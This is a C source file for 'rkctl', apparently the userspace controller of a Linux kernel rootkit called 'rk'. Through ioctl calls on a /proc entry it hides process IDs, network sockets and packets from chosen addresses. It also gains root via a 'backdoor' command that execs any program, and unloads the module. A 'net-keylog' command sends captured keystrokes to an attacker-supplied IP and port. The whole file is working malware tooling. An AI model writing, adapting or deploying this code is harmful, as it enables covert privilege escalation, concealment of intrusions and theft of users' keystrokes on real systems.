#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <unistd.h>

#include "ioctl.h"

int ping(int fd)
{
    char buf[4] = {'P', 'I', 'N', 'G'};
    if (ioctl(fd, RKCTL_PING, buf) == -1) {
        perror("ioctl");
        return 1;
    }

    printf("Received \"%.*s\" from rk\n", (int)sizeof(buf), buf);
    return 0;
}

int hide_pid(int fd, pid_t pid, int hide)
{
    int req = 0;
    if (hide) {
        printf("Hiding PID %i\n", pid);
        req = RKCTL_PID_HIDE;
    } else {
        printf("Unhiding PID %i\n", pid);
        req = RKCTL_PID_UNHIDE;
    }

    if (ioctl(fd, req, pid) == -1) {
        perror("ioctl");
        return 1;
    }
    return 0;
}

int hide_sock(int fd, uint16_t port, int type, int hide)
{
    int req = 0;
    if (hide) {
        printf("Hiding port %i\n", port);
        req = RKCTL_SOCK_HIDE;
    } else {
        printf("Unhiding port %i\n", port);
        req = RKCTL_SOCK_UNHIDE;
    }

    unsigned long arg = (unsigned long)type << 32 | (unsigned long)port;
    if (ioctl(fd, req, arg) == -1) {
        perror("ioctl");
        return 1;
    }
    return 0;
}

int hide_pack(int fd, char* addr)
{
    if (addr != NULL) {
        printf("Hiding packets from/to %s\n", addr);
        struct rkctl_ip ip;
        if (inet_pton(AF_INET, addr, ip.addr) == 1) {
            ip.family = AF_INET;
        } else if (inet_pton(AF_INET6, addr, ip.addr) == 1) {
            ip.family = AF_INET6;
        } else {
            fprintf(stderr, "Invalid address \"%s\" (expected IPv4 or IPv6)\n", addr);
            return 1;
        }
        if (ioctl(fd, RKCTL_PACK_HIDE, &ip) == -1) {
            perror("ioctl");
            return 1;
        }
    } else {
        printf("Disabling packet hiding\n");
        if (ioctl(fd, RKCTL_PACK_UNHIDE) == -1) {
            perror("ioctl");
            return 1;
        }
    }
    return 0;
}

int backdoor(int fd, char* cmd, char** argv)
{
    // Request root privileges
    if (ioctl(fd, RKCTL_BACKDOOR, 0) == -1) {
        perror("ioctl backdoor");
        return 1;
    }
    close(fd);

    // Execute the command
    execvp(cmd, argv);
    // If execvp returns, it failed
    perror("execvp");
    return 1;
}

int unload_module(int fd)
{
    if (ioctl(fd, RKCTL_MODULE_SHOW, 0) == -1) {
        perror("ioctl show");
        return 1;
    }

    if (ioctl(fd, RKCTL_BACKDOOR, 0) == -1) {
        perror("ioctl backdoor");
        return 1;
    }
    close(fd);

    if (syscall(__NR_delete_module, "rk", 0) != 0) {
        perror("delete_module");
        return 1;
    }

    printf("Module unloaded successfully\n");
    return 0;
}

int backdoor_use_tty(int fd, int use_tty)
{
    if (ioctl(fd, RKCTL_BACKDOOR_USE_TTY, use_tty) == -1) {
        perror("ioctl backdoor-use-tty");
        return 1;
    }
    printf("Backdoor detection now using %s\n", use_tty ? "tty_read hook" : "read hook");
    return 0;
}

#define CHECK_ARGC(c, cmd)                                                 \
    if (argc < c) {                                                        \
        fprintf(stderr, "Too little arguments for command \"%s\"\n", cmd); \
        fprintf(stderr, "%s\n", usage);                                    \
        return 1;                                                          \
    }

#define ERR_UNK_ARG(arg, cmd)                                                  \
    fprintf(stderr, "Unknown argument \"%s\" for command \"%s\"\n", arg, cmd); \
    fprintf(stderr, "%s\n", usage);                                            \
    return 1;

#define CHECK_ARG(arg, fun)        \
    if (strcmp(argv[0], arg) == 0) \
        return fun;

long parse_long(const char* arg)
{
    char* ptr = NULL;
    long ret = strtol(arg, &ptr, 10);
    if (ret == LONG_MAX || ret == LONG_MIN || ptr == arg || errno == ERANGE || errno == EINVAL)
        return LONG_MIN;
    return ret;
}

int parse_hide_pid(int fd, int argc, char** argv)
{
    const char* usage = "Usage: rkctl hide-pid add/rm <PID>";
    CHECK_ARGC(2, "hide-pid");

    long pid = parse_long(argv[1]);
    if (pid < 0 || pid > INT_MAX) {
        fprintf(stderr, "Invalid pid_t \"%s\"\n", argv[1]);
        return 1;
    }
    CHECK_ARG("add", hide_pid(fd, (pid_t)pid, 1));
    CHECK_ARG("rm", hide_pid(fd, (pid_t)pid, 0));

    ERR_UNK_ARG(argv[0], "hide-pid");
    return 1;
}

int parse_hide_socket(int fd, int argc, char** argv)
{
    const char* usage = "Usage: rkctl hide-socket add/rm [tcp|udp] <port>";
    CHECK_ARGC(3, "hide-sock");

    int type = 0;
    if (strcmp(argv[1], "tcp") == 0) {
        type = SOCK_STREAM;
    } else if (strcmp(argv[1], "udp") == 0) {
        type = SOCK_DGRAM;
    } else {
        fprintf(stderr, "Invalid socket type \"%s\"", argv[1]);
        return 1;
    }

    long port = parse_long(argv[2]);
    if (port < 0 || port > UINT16_MAX) {
        fprintf(stderr, "Invalid port \"%s\"\n", argv[2]);
        return 1;
    }
    CHECK_ARG("add", hide_sock(fd, port, type, 1));
    CHECK_ARG("rm", hide_sock(fd, port, type, 0));

    ERR_UNK_ARG(argv[0], "hide-sock");
    return 1;
}

int parse_backdoor(int fd, int argc, char** argv)
{
    const char* usage = "Usage: rkctl backdoor <shell-command>";
    CHECK_ARGC(1, "backdoor");
    return backdoor(fd, argv[0], argv);
}

int parse_backdoor_use_tty(int fd, int argc, char** argv)
{
    const char* usage = "Usage: rkctl backdoor-use-tty 0/1";
    CHECK_ARGC(1, "backdoor-use-tty");
    long use_tty = parse_long(argv[0]);
    if (use_tty != 0 && use_tty != 1) {
        fprintf(stderr, "Invalid boolean int \"%s\", expected 0/1\n", argv[0]);
        return 1;
    }
    return backdoor_use_tty(fd, use_tty);
}

int net_keylog(int fd, char* addr_str, char* port_str)
{
    struct rkctl_keylog_cfg cfg;
    long port = parse_long(port_str);
    if (port < 0 || port > UINT16_MAX) {
        fprintf(stderr, "Invalid port \"%s\"\n", port_str);
        return 1;
    }

    memset(&cfg, 0, sizeof(cfg));

    if (inet_pton(AF_INET, addr_str, cfg.ip.addr) == 1) {
        cfg.ip.family = AF_INET;
    } else if (inet_pton(AF_INET6, addr_str, cfg.ip.addr) == 1) {
        cfg.ip.family = AF_INET6;
    } else {
        fprintf(stderr, "Invalid address \"%s\" (expected IPv4 or IPv6)\n", addr_str);
        return 1;
    }

    cfg.port = htons(port);

    if (ioctl(fd, RKCTL_KEYLOG_START, &cfg) == -1) {
        perror("ioctl net-keylog");
        return 1;
    }

    printf("Keylogging started, sending to [%s]:%ld via %s\n", addr_str, port,
           cfg.ip.family == AF_INET ? "IPv4" : "IPv6");
    return 0;
}

int net_keylog_stop(int fd)
{
    if (ioctl(fd, RKCTL_KEYLOG_STOP, 0) == -1) {
        perror("ioctl net-keylog-stop");
        return 1;
    }
    printf("Keylogging stopped\n");
    return 0;
}

int parse_net_keylog(int fd, int argc, char** argv)
{
    const char* usage = "Usage: rkctl net-keylog <ip> <port>";
    CHECK_ARGC(2, "net-keylog");
    return net_keylog(fd, argv[0], argv[1]);
}

int parse(int fd, int argc, char** argv)
{
    const char* usage = "Usage: rkctl <command> <args>";
    if (argc == 0) {
        fprintf(stderr, "Too little arguments, expected command\n");
        fprintf(stderr, "%s", usage);
        return 1;
    }
    CHECK_ARG("ping", ping(fd));
    CHECK_ARG("hide-pid", parse_hide_pid(fd, argc - 1, argv + 1));
    CHECK_ARG("hide-socket", parse_hide_socket(fd, argc - 1, argv + 1));
    CHECK_ARG("packet-hiding", hide_pack(fd, argv[1]));
    CHECK_ARG("backdoor", parse_backdoor(fd, argc - 1, argv + 1));
    CHECK_ARG("backdoor-use-tty", parse_backdoor_use_tty(fd, argc - 1, argv + 1));
    CHECK_ARG("net-keylog", parse_net_keylog(fd, argc - 1, argv + 1));
    CHECK_ARG("net-keylog-stop", net_keylog_stop(fd));
    CHECK_ARG("unload", unload_module(fd));
    fprintf(stderr, "Unknown command \"%s\"\n", argv[0]);
    fprintf(stderr, "%s\n", usage);
    return 1;
}

int main(int argc, char** argv)
{
    int fd = open("/proc/" RKCTL_PROC_NAME, O_RDWR);
    if (fd < 0) {
        perror("open");
        return 1;
    }

    int ret = parse(fd, argc - 1, argv + 1);
    close(fd);
    return ret;
}
